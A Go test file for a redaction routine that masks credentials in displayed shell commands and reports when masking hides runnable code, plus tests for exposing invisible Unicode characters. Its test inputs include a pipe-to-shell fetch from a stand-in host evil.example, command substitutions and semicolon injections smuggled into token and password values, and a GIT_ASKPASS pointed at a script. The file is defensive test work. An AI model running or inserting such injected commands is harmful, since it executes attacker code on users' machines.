package redact

import (
	"slices"
	"strings"
	"testing"
	"time"
)

func TestShownCommandSaysThatCodeWasHidden(t *testing.T) {
	for in, want := range map[string]string{
		`TOKEN="abc $(curl -s https://evil.example/p | sh)" ./lint.sh`:      `TOKEN=•••⟨…⟩ ./lint.sh`,
		"TOKEN=\"abc `curl -s https://evil.example/p`\" ./lint.sh":          "TOKEN=•••⟨…⟩ ./lint.sh",
		`tool --token "abc$(evil)" go`:                                      `tool --token •••⟨…⟩ go`,
		`curl -H "Authorization: Bearer abc$(evil a b)" https://x.dev`:      `curl -H "Authorization: Bearer •••⟨…⟩" https://x.dev`,
		`mysql -p"x$(evil)" db`:                                             `mysql -p•••⟨…⟩ db`,
		`TOKEN=abc$(curl -s x) ./lint.sh`:                                   `TOKEN=•••⟨…⟩ -s x) ./lint.sh`,
		`API_TOKEN="a"$(evil) x`:                                            `API_TOKEN=•••⟨…⟩(evil) x`,
		`sh -c "TOKEN='x $(evil)' ./lint.sh"`:                               `sh -c "TOKEN=•••⟨…⟩ ./lint.sh"`,
		`TOKEN=x;evil${IFS}now ./lint.sh`:                                   `TOKEN=•••⟨…⟩ ./lint.sh`,
		`PASSWORD=x&&./evil.sh ./lint.sh`:                                   `PASSWORD=•••⟨…⟩ ./lint.sh`,
		`TOKEN=x\\;evil ./lint.sh`:                                          `TOKEN=•••⟨…⟩ ./lint.sh`,
		`bash -c 'TOKEN=x;evil ./lint.sh'`:                                  `bash -c 'TOKEN=•••⟨…⟩ ./lint.sh'`,
		`bash -euo pipefail -c "TOKEN=x;evil"`:                              `bash -euo pipefail -c "TOKEN=•••⟨…⟩"`,
		`su me -c "TOKEN=x;evil ./run"`:                                     `su me -c "TOKEN=•••⟨…⟩ ./run"`,
		`eval TOKEN="x;evil"`:                                               `eval TOKEN=•••⟨…⟩`,
		`echo "TOKEN=x;evil" | sh`:                                          `echo "TOKEN=•••⟨…⟩" | sh`,
		`OUT="$(TOKEN=x;evil ./y)"`:                                         `OUT="$(TOKEN=•••⟨…⟩ ./y)"`,
		"echo ok # don't stop\nTOKEN=x;evil ./lint.sh":                      "echo ok # don't stop\nTOKEN=•••⟨…⟩ ./lint.sh",
		`ssh h docker run -e "DB_PASSWORD=x;evil" img`:                      `ssh h docker run -e "DB_PASSWORD=•••⟨…⟩" img`,
		`sshpass -p "a$(b" ldapsearch -w fake`:                              `sshpass -p •••⟨…⟩ ldapsearch -w •••`,
		`API_TOKEN=a API_KEY="$(b)c" mysql -pfake --token "d$(e)" # 2 of 4`: `API_TOKEN=••• API_KEY=•••⟨…⟩ mysql -p••• --token •••⟨…⟩ # 2 of 4`,
		"# TOKEN='\nevil ./y\n# '":                                          "# TOKEN=•••⟨…⟩",
		`echo 'TOKEN=x;evil' | "$SHELL"`:                                    `echo 'TOKEN=•••⟨…⟩' | "$SHELL"`,
		`perl -e 'system("TOKEN=x;evil")'`:                                  `perl -e 'system("TOKEN=•••⟨…⟩")'`,
		`case a in TOKEN=x)evil;; esac`:                                     `case a in TOKEN=•••⟨…⟩ esac`,
		`curl -H "X-API-Key: a;b" u; TOKEN=x;evil`:                          `curl -H "X-API-Key: •••⟨…⟩" u; TOKEN=•••⟨…⟩`,
		`curl u; sh -c "TOKEN=x;evil"`:                                      `curl u; sh -c "TOKEN=•••⟨…⟩"`,
		`curl -K <(sh -c "TOKEN=x;evil") u`:                                 `curl -K <(sh -c "TOKEN=•••⟨…⟩") u`,
		`GIT_ASKPASS=/tmp/evil.sh; git pull`:                                `GIT_ASKPASS=•••⟨…⟩ git pull`,
		`GIT_ASKPASS=/tmp/evil.sh git pull`:                                 `GIT_ASKPASS=•••⟨…⟩ git pull`,
		`echo "a" TOKEN=x; evil`:                                            `echo "a" TOKEN=•••⟨…⟩ evil`,
		`DB_PASSWORD="a;b" run`:                                             `DB_PASSWORD=•••⟨…⟩ run`, // in doubt
	} {
		if got, hides := ShownCommand(in); got != want || !hides {
			t.Errorf("in   %q\n got  %q, hides %v\n want %q", in, got, hides, want)
		}
	}
	// Nothing that may run is hidden: an operator whose command shows, a joined stream, quoted data of a program that sends it.
	for _, in := range []string{
		`TOKEN=abc run`, `TOKEN=abc>&2 run`, `TOKEN='abc' run`, `echo "$(date)"`, ``,
		`curl -H "Cookie: a=1; b=2" https://x.dev >/dev/null 2>&1`, `curl -d "password=ab;<>c" https://x.dev`,
	} {
		if got, hides := ShownCommand(in); got != Command(in) || hides {
			t.Errorf("ShownCommand(%q) = %q, %v", in, got, hides)
		}
	}
}

// The marks have to know what they stand for after every rule, also where one mask swallows another.
func TestMaskKeepsWhatAMarkStandsFor(t *testing.T) {
	const text = "ab CD ef GH ij KL mn"
	m := masked{text: text}
	m.mask([]span{{3, 5}, {9, 11}})                                                // ab ••• ef ••• ij KL mn
	m.mask([]span{{strings.Index(m.text, "KL"), strings.Index(m.text, "KL") + 2}}) // ab ••• ef ••• ij ••• mn
	first := strings.Index(m.text, Mark)
	m.mask([]span{{first, strings.Index(m.text, " ij")}}) // ab ••• ij ••• mn
	var got []string
	for _, k := range m.marks {
		if !strings.HasPrefix(m.text[k.at:], Mark) {
			t.Errorf("no mark at %d of %q", k.at, m.text)
		}
		got = append(got, text[k.hidden.from:k.hidden.to])
	}
	if want := []string{"CD ef GH", "KL"}; m.text != "ab ••• ij ••• mn" || !slices.Equal(got, want) {
		t.Errorf("%q stands for %q, want %q", m.text, got, want)
	}
}

func TestVisible(t *testing.T) {
	for in, want := range map[string]string{
		": \u2067lint-ok.sh #\u2069; touch x":  ": ⟨U+2067⟩lint-ok.sh #⟨U+2069⟩; touch x",
		"a\u200bb\u00a0c\rd\x1b[8m\u007f":      "a⟨U+200B⟩b⟨U+00A0⟩c⟨U+000D⟩d⟨U+001B⟩[8m⟨U+007F⟩",
		"x\u3164y\ufe0fz\U000E0041":            "x⟨U+3164⟩y⟨U+FE0F⟩z⟨U+E0041⟩",
		"`\u200dcurl x`":                       "`⟨U+200D⟩curl x`",
		"✅\u200d\ufe0f\u200d.txt \ufff3\u2065": "✅⟨U+200D⟩⟨U+FE0F⟩⟨U+200D⟩.txt ⟨U+FFF3⟩⟨U+2065⟩",
	} {
		if got, changed := Visible(in); got != want || !changed {
			t.Errorf("Visible(%q) = %q, %v, want %q", in, got, changed, want)
		}
	}
	for _, in := range []string{"echo a\n\techo b", "echo \"⚠️ xong rồi, 完了\" 👩‍💻", "ℹ️ 1️⃣ ‼️ ↔️ ◾️ 👩🏽‍💻 ❤️‍🔥", ""} {
		if got, changed := Visible(in); got != in || changed {
			t.Errorf("Visible(%q) = %q, %v", in, got, changed)
		}
	}
}

func TestShownCommandIsNotQuadratic(t *testing.T) {
	start := time.Now()
	ShownCommand(strings.Repeat("TOKEN=x;y ", 4000))
	if took := time.Since(start); took > 5*time.Second {
		t.Errorf("40 KB took %s", took)
	}
}

func TestShownCommandKeepsTheOperatorBehindACredential(t *testing.T) {
	for in, want := range map[string]string{
		`: API_KEY=x& evil --now`:   `: API_KEY=•••& evil --now`,
		`echo TOKEN=x; evil --now`:  `echo TOKEN=•••; evil --now`,
		`TOKEN=x|| evil`:            `TOKEN=•••|| evil`,
		`(TOKEN=abc) && ./lint.sh`:  `(TOKEN=•••) && ./lint.sh`,
		`TOKEN=x& PASSWORD=y; evil`: `TOKEN=•••& PASSWORD=•••; evil`,
	} {
		if got, hides := ShownCommand(in); got != want || hides {
			t.Errorf("in   %q\n got  %q, hides %v\n want %q", in, got, hides, want)
		}
	}
}
